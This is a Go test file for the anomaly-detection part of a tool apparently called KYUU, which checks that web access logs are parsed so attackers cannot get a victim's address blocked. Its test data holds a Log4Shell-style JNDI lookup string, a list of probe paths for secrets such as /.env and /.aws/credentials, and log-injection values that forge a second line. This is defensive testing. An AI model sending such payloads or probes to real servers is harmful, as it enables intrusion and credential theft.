package anomaly

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Link2theWorld/kyuu/internal/core"
)

// logged is a line of an access log that begins with head.
func logged(head, request string, status int) string {
	return head + ` [20/Apr/2026:12:00:00 +0000] "` + request + ` HTTP/1.1" ` + fmt.Sprint(status) + ` 146 "-" "Mozilla/5.0 (X11; Linux x86_64)"`
}

// A client writes parts of the line itself: the name of the site, the header in which proxies name the client, and the user.
// None of them makes a request count for another address.
func TestWhoSentARequest(t *testing.T) {
	const (
		client  = "198.51.100.7"
		visitor = "203.0.113.9"
		victim  = "192.0.2.77"
		proxy   = "10.0.0.4"
	)
	of := func(n int, heads ...string) []string {
		var out []string
		for range n {
			out = append(out, heads...)
		}
		return out
	}
	direct := of(600, visitor+" - -")
	named := of(5, "shop.example.test "+visitor+" - -")
	header := of(5, visitor+" - -", victim+", "+visitor+" - -")
	behindProxy := of(5, visitor+" "+proxy+" - -", victim+", "+visitor+" "+proxy+" - -")
	for _, tc := range []struct {
		name   string
		before []string
		head   string
		want   string // "source site", with "?" after the source if someone else may have sent the request, and "user" at the end
	}{
		{"the client first", nil, client + " - -", client},
		{"with a port", nil, client + ":50123 - -", client},
		{"IPv6 with a port", nil, "[2001:db8::7]:50123 - -", "2001:db8::7"},
		{"a user", nil, client + " - admin", client + " user"},
		{"a user with a space", nil, client + " - John Smith", client + " user"},
		{"a user of nothing but a space", nil, client + " -  ", client + " user"},
		{"no user", nil, client + ` - ""`, client},
		{"a user that is an address", nil, client + " - " + victim, client + " user"},
		{"the site after the client", nil, client + " shop.example.test -", client},
		{"an address of the server after the client", of(600, visitor+" shop.example.test -"), client + " " + victim + " -", client},

		{"the site first", nil, "shop.example.test:443 " + client + " - -", client + " shop.example.test"},
		{"the site first, and a user", nil, "shop.example.test " + client + " - John Smith", client + " shop.example.test user"},
		{"the default site", nil, "_ " + client + " - -", client},
		{"the site first, and one name", nil, "shop.example.test " + client + " admin", client + " shop.example.test user"},
		{"an address for the site", named, victim + " " + client + " - -", client + " " + victim},
		{"an address for the site, and a user of nothing but a space", named, victim + " " + client + " -  ", client + " " + victim + " user"},
		{"no name of a site", named, "- " + client + " - -", client},

		{"a header of one address", header, client + " - -", client + "?"},
		{"a header with an address that the client sent", nil, victim + ", " + client + " - -", client + "?"},
		{"without a space", nil, victim + "," + client + " - -", client + "?"},
		{"a header that ends with a proxy", nil, victim + ", " + client + ", " + proxy + " - -", client + "?"},
		{"a header that ends with no address", nil, client + ", unknown - -", ""},
		{"no header", nil, "- - -", ""},
		{"a header with a whole line in it", nil, victim + " - x, " + client + " - -", victim + "? user"},
		{"a header with a site in it", header, "shop.example.test " + victim + " - -", victim + "? shop.example.test"},
		{"a header with a proxy in it", header, victim + " " + proxy + " - -", victim + "?"},

		{"a header and the proxy", nil, client + " " + proxy + " - -", client + "?"},
		{"a header with an address that the client sent, and the proxy", nil, victim + ", " + client + " " + proxy + " - -", client + "?"},
		{"a header with a whole line in it, and the proxy", behindProxy, victim + " " + proxy + " - x, " + client + " " + proxy + " - -", victim + "? user"},
		{"a header with a name in it, and the proxy", behindProxy, "shop.example.test, " + client + " " + proxy + " - -", client + "?"},
		{"a header past the proxy", behindProxy, victim + " " + client + " - -", victim + "?"},
		{"no header, and the proxy", behindProxy, "- " + proxy + " - -", proxy},

		{"a user with a whole line in it, in a log that begins with the client", direct, client + " - x, " + victim + " - -", client + " user"},
		{"a user with a whole line in it, in a new log", nil, client + " - x, " + victim + " - -", client + "? user"},
		{"a user with a whole line in it, in a log that begins with the site", of(600, "shop.example.test "+visitor+" - -"),
			"shop.example.test " + client + " - x " + victim + " - -", client + " shop.example.test user"},
		{"a new format", of(600, visitor+", "+visitor+" - -"), client + " - -", client + "?"},
		{"a new format for some time", slices.Concat(of(600, visitor+", "+visitor+" - -"), of(recentLines, visitor+" - -")), client + " - -", client},
		{"a name of the client", nil, "host7.example.test - -", ""},
	} {
		var f logFormat
		for _, head := range tc.before {
			f.parse(logged(head, "GET /", 200), noon)
		}
		e, ok := f.parse(logged(tc.head, "GET /.env", 404), noon)
		got := ""
		if ok {
			got = e.SourceIP
			if e.Unsure {
				got += "?"
			}
			if e.Host != "" {
				got += " " + e.Host
			}
			if e.HasUser {
				got += " user"
			}
		}
		if got != tc.want {
			t.Errorf("%s: %s: %q, want %q", tc.name, tc.head, got, tc.want)
		}
	}

	// No server accepts a site with spaces in its name.
	f := new(logFormat)
	f.parse(logged("shop.example.test "+visitor+" - -", "GET /", 200), noon)
	if e, ok := f.parse(logged(victim+" - x "+client+" - -", "GET /", 400), noon); ok {
		t.Errorf("a request for a site with a whole line in its name: %+v", e)
	}
	for range enoughLines + recentLines {
		f.parse(logged("shop.example.test "+visitor+" - -", "GET /", 200), noon)
	}
	f.parse(logged("a, b "+client+" - -", "GET /", 400), noon)
	for _, status := range []int{400, 404} {
		if e, _ := f.parse(logged(victim+" "+client+" - -", "GET /", status), noon); e.SourceIP != client || e.Unsure {
			t.Errorf("a request for a site by its address, answered with %d: %+v", status, e)
		}
	}
}

// The attacker names the victim in what a log begins with, so that KYUU blocks the victim.
func TestNobodyIsBlockedForAnother(t *testing.T) {
	const attacker, victim, proxy = "198.51.100.7", "192.0.2.77", "10.0.0.4"
	visits := func(head func(ip string) string) []string {
		var out []string
		for i := range 30 {
			out = append(out, logged(head(fmt.Sprintf("203.0.113.%d", i%7+1)), "GET /", 200))
		}
		return out
	}
	scan := func(head string) []string {
		var out []string
		for _, path := range []string{"/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/backup.sql", "/actuator/env", "/.aws/credentials", "/server-status", "/config.json", "/admin/config.php"} {
			for range 4 {
				out = append(out, logged(head, "GET "+path, 404))
			}
		}
		return out
	}
	for _, tc := range []struct {
		name  string
		lines []string
		sure  bool // that it was the attacker
	}{
		{"the site first", slices.Concat(visits(func(ip string) string { return "shop.example.test " + ip + " - -" }), scan(victim+" "+attacker+" - -")), true},
		{"a header first", slices.Concat(visits(func(ip string) string { return ip + ", " + ip + " - -" }), scan(victim+", "+attacker+" - -")), false},
		{"a header and the proxy", slices.Concat(visits(func(ip string) string { return ip + " " + proxy + " - -" }), scan(victim+", "+attacker+" "+proxy+" - -")), false},
		{"past the proxy", slices.Concat(visits(func(ip string) string { return ip + ", " + ip + " " + proxy + " - -" }), scan(victim+" "+attacker+" - -")), false},
		{"a user with a line in it", slices.Concat(visits(func(ip string) string { return ip + " - -" }), scan(victim+" - x, "+attacker+" - -")), false},
	} {
		events, _, _ := readLogs(t, nil, tc.lines)
		found := false
		for _, ev := range events {
			if ev.SourceIP == victim && ev.AskFirst == "" {
				t.Errorf("%s: the victim would be blocked: %s %s", tc.name, ev.Severity, ev.Summary)
			}
			found = found || ev.SourceIP == attacker && ev.AskFirst == "" || !tc.sure && ev.AskFirst == core.AskUnsureSource
		}
		if !found {
			t.Errorf("%s: nothing about the scan: %+v", tc.name, events)
		}
	}
}

// What an attacker writes into the log under the address of a victim does not weigh on the requests and logins of the victim.
func TestUnsureRequestsStayApart(t *testing.T) {
	const victim = "192.0.2.77"
	var ssh sshLog
	ssh.accept(noon.Add(10*time.Minute).Sub(sshTestBase), victim, "deploy", "password")
	for head, sure := range map[string]bool{victim + " - -": true, victim + " - x, 198.51.100.7 - -": false} {
		var lines []string
		for i := range 20 {
			lines = append(lines, logged(head, fmt.Sprintf("GET /item/%d?q=${jndi:ldap://203.0.113.5/a}", i), 404))
		}
		lines = append(lines, logged(victim+" - -", "GET /", 200), logged(victim+" - -", "GET /missing", 404))
		events, _, _ := readLogs(t, ssh.lines, lines)
		if login := withSignal(events, signalSSHLoginAfterWeb); len(login) > 0 != sure {
			t.Errorf("%s: %d logins after an attack", head, len(login))
		}
		for _, ev := range events {
			if ev.SourceIP != victim || (ev.AskFirst == "") != sure {
				t.Errorf("%s: %s %s %q %v %s", head, ev.Source, ev.Severity, ev.AskFirst, ev.Signals, ev.Summary)
			}
		}
	}
}

// A log that KYUU cannot read is not a log without attacks.
func TestUnknownLogFormat(t *testing.T) {
	line := func(head, request string) string { return logged(head, request, 200) }
	many := func(line string) []string { return slices.Repeat([]string{line}, unknownLines) }
	for _, tc := range []struct {
		name  string
		lines []string
		drain bool // whether Drain reports it
		run   bool
	}{
		{"a common log", many(line("198.51.100.7 - -", "GET /")), false, false},
		{"requests that are no requests", many(`198.51.100.7 - - [20/Apr/2026:12:00:00 +0000] "\x16\x03\x01" 400 157 "-" "-"`), false, false},
		{"names instead of addresses", many(line("host7.example.test - -", "GET /")), true, true},
		{"only a few lines", many(line("host7.example.test - -", "GET /"))[:3], true, false},
		{"no addresses", many(line("- - -", "GET /")), true, true},
		{"columns", many("2026-04-20 12:00:00 W3SVC1 GET / - 80 - 198.51.100.7 200 0 0"), true, true},
		{"some other lines", append(many("starting"), line("198.51.100.7 - -", "GET /")), false, false},
	} {
		path := filepath.Join(t.TempDir(), "access.log")
		if err := os.WriteFile(path, []byte(strings.Join(tc.lines, "\n")+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		w, err := NewLogTailWatcher(LogTailWatcherConfig{AccessLogPaths: []string{path}})
		if err != nil {
			t.Fatal(err)
		}
		_, err = w.Drain(context.Background())
		var unread LogErrors
		if got := errors.As(err, &unread) && unread[0].Path == path && errors.Is(unread[0].Err, ErrLogFormat); got != tc.drain || !got && err != nil {
			t.Errorf("%s: Drain: %v", tc.name, err)
		}

		told := make(chan LogError, 1)
		runLogWatcher(t, LogTailWatcherConfig{AccessLogPaths: []string{path}, PollInterval: time.Millisecond, OnUnread: func(e LogError) { told <- e }})
		select {
		case e := <-told:
			if !tc.run || !errors.Is(e.Err, ErrLogFormat) {
				t.Errorf("%s: Run: %v", tc.name, e)
			}
		case <-time.After(map[bool]time.Duration{true: 10 * time.Second, false: 100 * time.Millisecond}[tc.run]):
			if tc.run {
				t.Errorf("%s: Run says nothing", tc.name)
			}
		}
	}
}

// Run looks back at the log to learn what its lines begin with.
func TestRunKnowsTheLogFromBefore(t *testing.T) {
	const attacker, victim = "198.51.100.7", "192.0.2.77"
	path := filepath.Join(t.TempDir(), "access.log")
	if err := os.WriteFile(path, []byte(strings.Repeat(logged("203.0.113.9 - -", "GET /", 200)+"\n", 600)), 0o600); err != nil {
		t.Fatal(err)
	}
	events := make(chan AnomalyEvent, 100)
	started := make(chan struct{}, 100)
	runLogWatcher(t, LogTailWatcherConfig{
		AccessLogPaths: []string{path}, PollInterval: time.Millisecond, StartAtEnd: true, Clock: func() time.Time { return noon },
		DecoyPaths: func(context.Context) ([]string, error) {
			select {
			case started <- struct{}{}:
			default:
			}
			return nil, nil
		},
		OnAnomaly: func(_ context.Context, ev AnomalyEvent) { events <- ev },
	})
	<-started
	<-started // the first round is over
	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.WriteString(attacker + " - x, " + victim + ` - - [20/Apr/2026:12:00:00 +0000] "GET /.git/config HTTP/1.1" 404 146 "-" "nuclei"` + "\n"); err != nil {
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}
	if ev := within(t, events); ev.SourceIP != attacker || ev.AskFirst != "" {
		t.Errorf("%s %q %s", ev.SourceIP, ev.AskFirst, ev.Summary)
	}
}
